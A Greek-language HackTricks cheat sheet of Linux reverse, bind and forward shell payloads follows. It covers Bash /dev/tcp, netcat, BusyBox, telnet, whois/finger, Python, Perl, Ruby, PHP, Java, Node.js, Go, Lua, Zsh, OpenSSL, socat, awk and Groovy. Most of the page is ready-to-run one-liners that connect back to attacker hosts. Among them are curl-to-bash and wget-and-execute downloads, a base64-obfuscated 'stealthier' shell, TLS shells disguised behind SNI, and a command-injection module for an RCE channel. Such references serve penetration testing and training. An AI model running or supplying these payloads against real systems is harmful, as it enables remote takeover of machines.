# <span class="translation-source-anchor" id="shells---linux"></span>Κελύφη - Linux

{{#include ../../banners/hacktricks-training.md}}

Αν έχετε ερωτήσεις σχετικά με κάποιο από αυτά τα κελύφη, μπορείτε να τα ελέγξετε στο [explainshell](https://explainshell.com/).<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>Πλήρες TTY

**Μόλις αποκτήσετε ένα αντίστροφο κέλυφος**[ **διαβάστε αυτήν τη σελίδα για να αποκτήσετε ένα πλήρες TTY**](full-ttys.md).

Τα βασικά payload αντίστροφου κελύφους που συγκεντρώνονται παρακάτω τεκμηριώνονται επίσης στα cheat sheet των HighOn.Coffee και PayloadsAllTheThings· πριν επιλέξετε κάποιο, επαληθεύστε ότι ο διερμηνευτής και τα βοηθητικά προγράμματα είναι διαθέσιμα στο σύστημα-στόχο.<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

Μην ξεχάσετε να ελέγξετε και άλλα κελύφη: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh και bash.

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>Κέλυφος με ασφαλή σύμβολα

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>Επεξήγηση κελύφους

Τα παρακάτω σημεία συνοψίζουν την τεκμηριωμένη συμπεριφορά του Bash για διαδραστική λειτουργία και ανακατεύθυνση:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: Αυτό το τμήμα της εντολής εκκινεί ένα διαδραστικό κέλυφος Bash (`-i`).
2. **`>&`**: Αυτό το τμήμα της εντολής είναι μια συντομογραφία για την **ανακατεύθυνση τόσο της τυπικής εξόδου** (`stdout`) και **της τυπικής εξόδου σφαλμάτων** (`stderr`) στον **ίδιο προορισμό**.
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: Πρόκειται για ένα ειδικό αρχείο που **αντιπροσωπεύει μια σύνδεση TCP προς τη συγκεκριμένη διεύθυνση IP και θύρα**.
   - Με την **ανακατεύθυνση των ροών εξόδου και σφαλμάτων σε αυτό το αρχείο**, η εντολή ουσιαστικά στέλνει την έξοδο της διαδραστικής συνεδρίας κελύφους στον υπολογιστή του επιτιθέμενου.
4. **`0>&1`**: Αυτό το τμήμα της εντολής **ανακατευθύνει την τυπική είσοδο (`stdin`) στον ίδιο προορισμό με την τυπική έξοδο (`stdout`)**.

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>Δημιουργία σε αρχείο και εκτέλεση

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>Κέλυφος προώθησης

Όταν είναι διαθέσιμο το RCE, αλλά ένα αντίστροφο κέλυφος αποκλείεται από τείχος προστασίας, NAT ή φιλτράρισμα εξερχόμενης κίνησης, ένα κέλυφος προώθησης μέσω του καναλιού RCE μπορεί να προσφέρει μια ημι-διαδραστική συνεδρία.<sup>[[12]](#references)</sup>

Ένα προτεινόμενο εργαλείο για αυτόν τον σκοπό είναι το [toboggan](https://github.com/n3rada/toboggan.git), το οποίο περιβάλλει έναν μηχανισμό εκτέλεσης εντολών με μια διαδραστική συνεδρία.<sup>[[12]](#references)</sup>

Για να χρησιμοποιήσετε το toboggan, δημιουργήστε μια λειτουργική μονάδα Python προσαρμοσμένη στο πλαίσιο RCE του συστήματος-στόχου σας· η διεπαφή της μονάδας απαιτεί μια συνάρτηση `execute(command, timeout)` που επιστρέφει την έξοδο της εντολής.<sup>[[12]](#references)</sup> Για παράδειγμα, μια μονάδα με όνομα `nix.py` θα μπορούσε να έχει την εξής δομή:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Εκτελέστε τη μονάδα με την τρέχουσα μορφή γραμμής εντολών του toboggan:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

Έτσι ξεκινά η διαδραστική συνεδρία. Για το ενσωματωμένο backend του Burp Suite, χρησιμοποιήστε το `toboggan --request burp_request.xml`· για backend που περιβάλλει εντολές, χρησιμοποιήστε το `toboggan --exec-wrapper '<command_template>'`.<sup>[[12]](#references)</sup>

Μια άλλη δυνατότητα είναι η υλοποίηση κελύφους προώθησης του `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[13]](#references)</sup>

Πρέπει να τροποποιήσετε τα εξής:<sup>[[13]](#references)</sup>

- Το URL του ευάλωτου κεντρικού υπολογιστή
- Το πρόθεμα και το επίθημα του payload σας (αν υπάρχουν)
- Ο τρόπος αποστολής του payload (κεφαλίδες; δεδομένα; πρόσθετες πληροφορίες;)

Στη συνέχεια, μπορείτε να **στείλετε εντολές** ή να χρησιμοποιήσετε την **`upgrade` εντολή** για να αποκτήσετε ένα πλήρες PTY· η υλοποίηση ελέγχει την έξοδο σε κατά προσέγγιση διαστήματα 1,3 δευτερολέπτων.<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

Το BusyBox συνδυάζει πολλά βοηθητικά προγράμματα σε ένα μικρό εκτελέσιμο αρχείο και είναι συνηθισμένο σε μικρά ή ενσωματωμένα συστήματα Linux. Αν δεν υπάρχει αυτόνομο `nc`, ελέγξτε αν το BusyBox το διαθέτει:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

Αν υπάρχει το `busybox nc`, αλλά η διαδραστική εκτέλεση είναι ασταθής, προσαρμόστε το μοτίβο FIFO από την ενότητα `nc` σε αυτό το applet:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

Ανατρέξτε στις επίσημες οδηγίες ανάπτυξης στη διεύθυνση [https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/).<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**Επιτιθέμενος**

```bash
while true; do nc -l <port>; done
```

Χρησιμοποιήστε την ίδια ακολουθία εισαγωγής Enter/CTRL+D που περιγράφεται στην ενότητα Whois.<sup>[[3]](#references)</sup>

**Θύμα**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>Μέσω ρητά καθορισμένου εξερχόμενου διακομιστή μεσολάβησης

Αν ο στόχος μπορεί να συνδεθεί με διακομιστή μεσολάβησης HTTP `CONNECT` ή SOCKS, αλλά δεν μπορεί να ανοίξει απευθείας σύνδεση TCP με τον ακροατή, χρησιμοποιήστε το **Ncat** σε λειτουργία σύνδεσης. Ο διακομιστής μεσολάβησης πρέπει να επιτρέπει τη δημιουργία σήραγγας προς τον υπολογιστή και τη θύρα του listener· το `CONNECT` προωθεί μόνο byte μετά την εγκατάσταση, επομένως ένα απλό κέλυφος **δεν** αποτελεί κίνηση HTTP ούτε κρυπτογραφείται απλώς και μόνο επειδή χρησιμοποιεί διακομιστή μεσολάβησης HTTP.<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

Για διακομιστή μεσολάβησης που απαιτεί έλεγχο ταυτότητας, το Ncat δέχεται `--proxy-auth` ή `NCAT_PROXY_AUTH` (το δεύτερο αποφεύγει την τοποθέτηση διαπιστευτηρίων στα ορίσματα εντολών).<sup>[[23]](#references)</sup> Από προεπιλογή, ο διακομιστής μεσολάβησης επιλύει τα ονόματα κεντρικών υπολογιστών προορισμού· χρησιμοποιήστε το `--proxy-dns local` μόνο όταν απαιτείται τοπική επίλυση.<sup>[[23]](#references)</sup> Αν ο διακομιστής μεσολάβησης επιβάλλει TLS ή πρωτόκολλα εφαρμογών πέρα από το `CONNECT`, χρησιμοποιήστε κατάλληλη κρυπτογραφημένη μεταφορά αντί να υποθέτετε ότι η θύρα 443 μεταμφιέζει ένα απλό κέλυφος· δείτε την ενότητα [δημιουργία σηράγγων και προώθηση θυρών](../tunneling-and-port-forwarding.md) για μεταφορά μέσω WebSocket.<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (ενσωματωμένο TCP)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – σύγχρονο listener τύπου netcat, γραμμένο σε Rust.<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

Οι δυνατότητες που τεκμηριώνονται από το έργο περιλαμβάνουν:<sup>[[5]](#references)</sup>
- Ιστορικό εντολών και συμπλήρωση με το πλήκτρο Tab στη διαδραστική λειτουργία
- `-s` για επιλογή του εκτελέσιμου κελύφους που χρησιμοποιείται από το `connect`

## pwncat-cs

Αν διαθέτετε ήδη **οποιοδήποτε ακατέργαστο αντίστροφο κέλυφος** , αλλά θέλετε έναν listener που μπορεί να δημιουργήσει μια πιο χρηστική συνεδρία, το `pwncat-cs` μπορεί να διαχειριστεί τη σύνδεση και να επιχειρήσει να δημιουργήσει ένα απομακρυσμένο PTY.<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

Υποστηρίζει επίσης κανάλια **κρυπτογραφημένα** `ssl-bind` και `ssl-connect`, ώστε να μπορείτε να το συνδυάσετε με φορτία `ncat --ssl` ή `socat OPENSSL:` όταν χρειάζεστε κρυπτογράφηση μεταφοράς.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (κρυπτογραφημένο και έτοιμο για pivoting)

Το `revsh` είναι ένα μικρό πρόγραμμα-πελάτης/διακομιστής σε C, το οποίο παρέχει πλήρες TTY μέσω μιας **κρυπτογραφημένης σήραγγας Diffie-Hellman** και μπορεί προαιρετικά να συνδέσει μια διεπαφή **TUN/TAP** για reverse pivoting τύπου VPN.<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

Οι χρήσιμες σημαίες που τεκμηριώνονται από το `revsh` περιλαμβάνουν:<sup>[[6]](#references)</sup>
- `-b`: λειτουργία bind-shell (ενεργοποιήστε την και στα δύο άκρα)
- `-D [LHOST:]LPORT` ή `-B [RHOST:]RPORT`: δυναμική προώθηση SOCKS 4/4a/5
- `-x`: απενεργοποίηση της αυτόματης ρύθμισης διακομιστών μεσολάβησης, συμπεριλαμβανομένης της προεπιλεγμένης ρύθμισης TUN/TAP

Η κρυπτογραφημένη σήραγγα αποτρέπει την έκθεση της κίνησης του κελύφους ως απλού κειμένου, αλλά από μόνη της δεν παρακάμπτει την πολιτική δικτύου.<sup>[[6]](#references)</sup>

## OpenSSL

Αυτή η ενότητα χρησιμοποιεί τις εντολές `req`, `s_server` και `s_client` του OpenSSL για τη δημιουργία πιστοποιητικού και τη μεταφορά ενός κελύφους μέσω TLS.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

Ο επιτιθέμενος (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

Το θύμα

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

Μπορείτε ακόμη να χρησιμοποιήσετε το κλασικό μοτίβο **δύο ακροατών** , όταν θέλετε ξεχωριστά κανάλια εισόδου/εξόδου.<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>Κέλυφος σύνδεσης

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Αντίστροφο κέλυφος

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**Επιτιθέμενος**

```bash
while true; do nc -l 79; done
```

Για να στείλετε την εντολή, γράψτε την, πατήστε Enter και έπειτα CTRL+D (για να διακόψετε το STDIN).<sup>[[3]](#references)</sup>

**Θύμα**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

Θα επιχειρήσει να συνδεθεί στο σύστημά σας στη θύρα 6001.<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Για να λάβετε το αντίστροφο κέλυφος, χρησιμοποιήστε έναν διακομιστή X που ακούει στη θύρα 6001, όπως φαίνεται παρακάτω.<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

από τον/την [frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76). ΣΗΜΕΙΩΣΗ: Το αντίστροφο κέλυφος Java λειτουργεί επίσης με το Groovy.<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Οδηγός αντίστροφου κελύφους: PHP, ASP, Netcat, Bash και Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Οδηγός αντίστροφου κελύφους](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Χρήση των Whois και Finger για αντίστροφα κελύφη](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings - Συνοπτικός οδηγός αντίστροφων κελυφών](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat - Ο σύγχρονος ακροατής θυρών και αντίστροφο κέλυφος](https://github.com/robiot/rustcat)
- [6] [revsh - Αντίστροφο κέλυφος με υποστήριξη τερματικού, διοχέτευση δεδομένων και προηγμένες δυνατότητες pivoting](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) - πλατφόρμα μετά την εκμετάλλευση](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Εγχειρίδιο αναφοράς του Bash: Ανακατευθύνσεις](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Εγχειρίδιο αναφοράς του Bash: Εκκίνηση του Bash](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Οδηγίες ανάπτυξης του Global Socket](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Αντίστροφο κέλυφος αποκλειστικά με Groovy/Java](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Δρομολόγηση μέσω διακομιστή μεσολάβησης Ncat](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Εκτέλεση εντολών μέσω Ncat](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Οδηγός αναφοράς του Ncat](https://nmap.org/book/ncat-man.html)
- [24] [ΑΡΧΕΙΟ README του wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
